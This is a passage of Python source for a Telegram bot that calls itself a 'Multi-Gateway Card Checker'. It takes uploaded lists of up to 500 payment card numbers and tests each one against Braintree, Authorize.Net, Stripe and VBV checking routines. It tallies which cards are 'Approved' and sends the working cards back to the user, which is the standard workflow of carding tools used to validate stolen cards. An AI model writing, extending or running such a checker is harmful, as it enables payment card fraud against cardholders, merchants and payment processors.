    
    try:
        # Download file
        file = await context.bot.get_file(document.file_id)
        file_content = await file.download_as_bytearray()
        
        # Parse cards from file
        cards_text = file_content.decode('utf-8', errors='ignore')
        cards = [line.strip() for line in cards_text.split('\n') if line.strip()]
        
        if not cards:
            await update.message.reply_text("❌ <b>No cards found in file!</b>", parse_mode='HTML')
            return
        
        # Limit to 500 cards per file
        if len(cards) > 500:
            await update.message.reply_text(
                f"⚠️ <b>File contains {len(cards)} cards. Processing first 500 only.</b>",
                parse_mode='HTML'
            )
            cards = cards[:500]
        
        # Ask user to select gateway
        await update.message.reply_text(
            f"📂 <b>Mass Check Started</b>\n\n"
            f"📊 <b>Total Cards:</b> {len(cards)}\n\n"
            f"<b>Select Gateway:</b>\n"
            f"• /chk - Braintree\n"
            f"• /b3 - Braintree B3\n"
            f"• /br - Braintree Charge\n"
            f"• /at - Authorize.Net\n"
            f"• /st - Stripe\n"
            f"• /vbv - VBV Checker\n\n"
            f"Reply with command + 'mass' (e.g., <code>/st mass</code>)",
            parse_mode='HTML'
        )
        
        # Store cards in context for later use
        context.user_data['mass_check_cards'] = cards
        
    except Exception as e:
        await update.message.reply_text(f"❌ <b>Error reading file:</b> {str(e)[:100]}", parse_mode='HTML')


async def handle_mass_check(update: Update, context: ContextTypes.DEFAULT_TYPE, gateway: str):
    """Process mass checking for uploaded cards"""
    if 'mass_check_cards' not in context.user_data:
        await update.message.reply_text(
            "❌ <b>No cards loaded!</b>\n\nPlease send a .txt file first.",
            parse_mode='HTML'
        )
        return
    
    cards = context.user_data['mass_check_cards']
    user_id = update.effective_user.id
    
    gateway_name = "Braintree" if gateway == "braintree" else ("Braintree B3" if gateway == "braintree_b3" else ("Braintree Charge" if gateway == "braintree_br" else ("Authorize.Net" if gateway == "authorize" else ("VBV Checker" if gateway == "vbv" else "Stripe"))))
    gateway_emoji = "🔵" if gateway == "braintree" else ("🟡" if gateway == "braintree_b3" else ("💰" if gateway == "braintree_br" else ("🟢" if gateway == "authorize" else ("🔒" if gateway == "vbv" else "🟣"))))
    
    status_msg = await update.message.reply_text(
        f"🔄 <b>Mass Checking Started</b>\n\n"
        f"{gateway_emoji} <b>Gateway:</b> {gateway_name}\n"
        f"📊 <b>Total Cards:</b> {len(cards)}\n"
        f"✅ <b>Approved:</b> 0\n"
        f"❌ <b>Declined:</b> 0\n\n"
        f"⏳ Processing...",
        parse_mode='HTML'
    )
    
    approved = 0
    declined = 0
    approved_cards = []
    
    for idx, card in enumerate(cards, 1):
        # Check card
        if gateway == "braintree":
            result = check_card_braintree(card)
        elif gateway == "braintree_b3":
            result = check_card_braintree_b3(card)
        elif gateway == "braintree_br":
            result = check_card_braintree_br(card)
        elif gateway == "authorize":
            result = check_card_authorize(card)
        elif gateway == "vbv":
            result = check_card_vbv(card)
        else:
            result = check_card_stripe(card)
        
        # Update stats
        update_stats(user_id, result["Status"], result["Gateway"])
        
        if "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱" in result["Status"]:
            approved += 1
            approved_cards.append(f"{card} - {result['Response']}")
        else:
            declined += 1
        
        # Update status every 5 cards
        if idx % 5 == 0 or idx == len(cards):
            await status_msg.edit_text(
                f"🔄 <b>Mass Checking in Progress</b>\n\n"
                f"{gateway_emoji} <b>Gateway:</b> {gateway_name}\n"
                f"📊 <b>Progress:</b> {idx}/{len(cards)}\n"
                f"✅ <b>Approved:</b> {approved}\n"
                f"❌ <b>Declined:</b> {declined}\n\n"
                f"⏳ Processing...",
                parse_mode='HTML'
            )
    
    # Final summary
    summary = (
        f"✅ <b>Mass Check Completed!</b>\n\n"
        f"{gateway_emoji} <b>Gateway:</b> {gateway_name}\n"
        f"📊 <b>Total Checked:</b> {len(cards)}\n"
        f"✅ <b>Approved:</b> {approved}\n"
        f"❌ <b>Declined:</b> {declined}\n"
        f"📈 <b>Success Rate:</b> {(approved/len(cards)*100):.1f}%\n\n"
        f"👤 <b>Checked by:</b> {update.effective_user.first_name}\n"
        f"👨‍💻 <b>Owner:</b> {OWNER}"
    )
    
    await status_msg.edit_text(summary, parse_mode='HTML')
    
    # Send approved cards if any
    if approved_cards:
        approved_text = "\n".join(approved_cards[:20])  # Limit to 20 to avoid message length issues
        if len(approved_cards) > 20:
            approved_text += f"\n\n... and {len(approved_cards) - 20} more"
        
        await update.message.reply_text(
            f"✅ <b>Approved Cards:</b>\n\n<code>{approved_text}</code>",
            parse_mode='HTML'
        )
    
    # Clear stored cards
    del context.user_data['mass_check_cards']


async def error_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    logger.error(f"Error: {context.error}")


def main():
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    
    print("Starting Multi-Gateway Card Checker Bot...")
    print("Braintree - /chk | B3 - /b3 | BR - /br | Authorize.Net - /at | Stripe - /st | VBV - /vbv")
    print(f"Owner: {OWNER}\n")
    
    application = Application.builder().token(BOT_TOKEN).build()
    
    application.add_handler(CommandHandler("start", start_command))
    application.add_handler(CommandHandler("help", help_command))
    application.add_handler(CommandHandler("stats", stats_command))
    application.add_handler(CommandHandler("chk", chk_command))
    application.add_handler(CommandHandler("b3", b3_command))
    application.add_handler(CommandHandler("br", br_command))
    application.add_handler(CommandHandler("at", at_command))
    application.add_handler(CommandHandler("st", st_command))
    application.add_handler(CommandHandler("vbv", vbv_command))
    application.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    application.add_error_handler(error_handler)
    
    print("Bot started successfully!\n")
    application.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()
